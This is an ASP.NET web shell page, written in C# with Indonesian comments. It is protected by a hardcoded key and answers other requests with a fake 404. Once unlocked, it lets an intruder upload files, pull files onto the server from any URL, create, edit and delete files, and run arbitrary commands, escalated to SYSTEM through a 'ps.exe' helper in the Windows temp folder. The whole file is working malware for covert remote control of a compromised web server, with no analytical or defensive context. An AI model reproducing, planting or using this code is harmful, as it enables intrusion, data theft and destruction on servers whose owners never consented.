<%@ Page Language="C#" Debug="true" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Web" %>

<script runat="server">
    string key = "LojinLord"; 
    string cwd = "";
    string msg = "";
    string output = "";

    void Page_Load(object sender, EventArgs e) {
        if (Request["k"] != key) { Response.StatusCode = 404; Response.End(); return; }

        string reqPath = Request["path"];
        cwd = string.IsNullOrEmpty(reqPath) ? Server.MapPath(".") : reqPath;
        try { cwd = Path.GetFullPath(cwd); if (!Directory.Exists(cwd)) cwd = Server.MapPath("."); } catch { cwd = Server.MapPath("."); }

        // Upload File Biasa
        if (Request.Files.Count > 0 && Request.Files[0].FileName != "") {
            try {
                string target = Path.Combine(cwd, Path.GetFileName(Request.Files[0].FileName));
                Request.Files[0].SaveAs(target);
                msg = "<font color='green'>File Uploaded!</font>";
            } catch (Exception ex) { msg = "<font color='red'>Upload Failed: " + ex.Message + "</font>"; }
        }

        // Wget (Download dari URL)
        if (!string.IsNullOrEmpty(Request["darilink"]) && !string.IsNullOrEmpty(Request["namalink"])) {
            try {
                string target = Path.Combine(cwd, Request["namalink"]);
                System.Net.WebClient wc = new System.Net.WebClient();
                wc.Headers.Add("User-Agent", "Mozilla/5.0");
                wc.DownloadFile(Request["darilink"], target);
                msg = "<font color='green'>Wget Success!</font>";
            } catch (Exception ex) { msg = "<font color='red'>Wget Failed: " + ex.Message + "</font>"; }
        }

        // Create File/Folder
        if (!string.IsNullOrEmpty(Request["createfile"])) {
            try { File.WriteAllText(Path.Combine(cwd, Request["createfile"]), ""); msg = "<font color='green'>File Created!</font>"; } catch (Exception ex) { msg = "<font color='red'>Error: " + ex.Message + "</font>"; }
        }
        if (!string.IsNullOrEmpty(Request["createfolder"])) {
            try { Directory.CreateDirectory(Path.Combine(cwd, Request["createfolder"])); msg = "<font color='green'>Folder Created!</font>"; } catch (Exception ex) { msg = "<font color='red'>Error: " + ex.Message + "</font>"; }
        }

        // Delete
        if (!string.IsNullOrEmpty(Request["del"])) {
            try {
                string target = Path.Combine(cwd, Request["del"]);
                if (Directory.Exists(target)) Directory.Delete(target, true);
                else if (File.Exists(target)) File.Delete(target);
                msg = "<font color='green'>Deleted!</font>";
            } catch (Exception ex) { msg = "<font color='red'>Error: " + ex.Message + "</font>"; }
        }

        // Save Edit
        if (!string.IsNullOrEmpty(Request["save_edit"]) && !string.IsNullOrEmpty(Request["edit_path"])) {
            try { File.WriteAllText(Request["edit_path"], Request["content"]); msg = "<font color='green'>Saved!</font>"; } catch (Exception ex) { msg = "<font color='red'>Error: " + ex.Message + "</font>"; }
        }

        // Command Execution (via ps.exe / SYSTEM)
        if (!string.IsNullOrEmpty(Request["cmd"])) {
            string tempOut = Path.GetTempFileName();
            try {
                string psExe = @"C:\Windows\Temp\ps.exe";
                // Jika ps.exe ada, eksekusi sebagai SYSTEM
                string cmdline = File.Exists(psExe) ? string.Format("\"{0}\" -c \"cmd /c {1} > {2}\"", psExe, Request["cmd"], tempOut) : string.Format("/c {0} > {1}", Request["cmd"], tempOut);
                ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", cmdline);
                psi.UseShellExecute = false; psi.CreateNoWindow = true;
                Process p = Process.Start(psi); p.WaitForExit();
                output = File.Exists(tempOut) ? File.ReadAllText(tempOut) : "[-] No output.";
                File.Delete(tempOut);
            } catch (Exception ex) { output = "[-] Cmd Failed: " + ex.Message; }
        }
    }
</script>

<!DOCTYPE html>
<html>
<head>
    <title>.</title>
    <style>
        body { background: #0d1117; color: #c9d1d9; font-family: monospace; padding: 20px; }
        pre { background: #161b22; padding: 10px; border-radius: 5px; overflow-x: auto; color: #7ee787; }
        input, button, textarea { background: #21262d; color: #fff; border: 1px solid #30363d; padding: 5px; font-family: monospace; }
        a { color: #58a6ff; text-decoration: none; }
        .box { border: 1px solid #30363d; padding: 15px; margin-bottom: 15px; border-radius: 5px; }
        table { width: 100%; border-collapse: collapse; text-align: left; }
        th, td { padding: 8px; border-bottom: 1px solid #30363d; }
    </style>
</head>
<body>
    <h3># <%= Server.HtmlEncode(cwd) %></h3>
    <% if (!string.IsNullOrEmpty(msg)) { %><div style="color:#f0883e; margin-bottom:10px;"><%= msg %></div><% } %>

    <div class="box">
        <form method="POST">
            <input type="hidden" name="k" value="<%= key %>">
            <input type="text" name="path" value="<%= Server.HtmlEncode(cwd) %>" style="width: 60%;">
            <button type="submit">Go</button>
        </form>
    </div>

    <div class="box">
        <form method="POST" enctype="multipart/form-data" style="display:inline-block; margin-right: 20px;">
            <input type="hidden" name="k" value="<%= key %>">
            <input type="file" name="f"><button type="submit">Upload</button>
        </form>
        <form method="POST" style="display:inline-block; margin-right: 20px;">
            <input type="hidden" name="k" value="<%= key %>">
            <input type="text" name="createfile" placeholder="file.txt" style="width: 120px;"><button type="submit">Create File</button>
        </form>
        <form method="POST" style="display:inline-block;">
            <input type="hidden" name="k" value="<%= key %>">
            <input type="text" name="createfolder" placeholder="folder" style="width: 120px;"><button type="submit">Create Dir</button>
        </form>
    </div>

    <div class="box">
        <form method="POST">
            <input type="hidden" name="k" value="<%= key %>">
            <input type="text" name="cmd" placeholder="whoami" style="width: 70%;">
            <button type="submit">Run (SYSTEM)</button>
        </form>
        <% if (!string.IsNullOrEmpty(output)) { %><pre><%= Server.HtmlEncode(output) %></pre><% } %>
    </div>

    <div class="box">
        <table>
            <tr><th>Name</th><th>Size</th><th>Action</th></tr>
            <% 
                try {
                    foreach (string d in Directory.GetDirectories(cwd)) {
                        string name = Path.GetFileName(d);
                        Response.Write("<tr><td>[DIR] <a href='?k=" + key + "&path=" + Server.UrlEncode(d) + "'>" + Server.HtmlEncode(name) + "</a></td><td>-</td><td><a href='?k=" + key + "&path=" + Server.UrlEncode(cwd) + "&del=" + Server.UrlEncode(name) + "'>del</a></td></tr>");
                    }
                    foreach (string f in Directory.GetFiles(cwd)) {
                        string name = Path.GetFileName(f);
                        Response.Write("<tr><td>[FILE] " + Server.HtmlEncode(name) + "</td><td>" + new FileInfo(f).Length + " b</td><td><a href='?k=" + key + "&path=" + Server.UrlEncode(cwd) + "&del=" + Server.UrlEncode(name) + "'>del</a></td></tr>");
                    }
                } catch (Exception ex) { Response.Write("<tr><td colspan='3'><font color='red'>Error listing files: " + ex.Message + "</font></td></tr>"); }
            %>
        </table>
    </div>
</body>
</html>
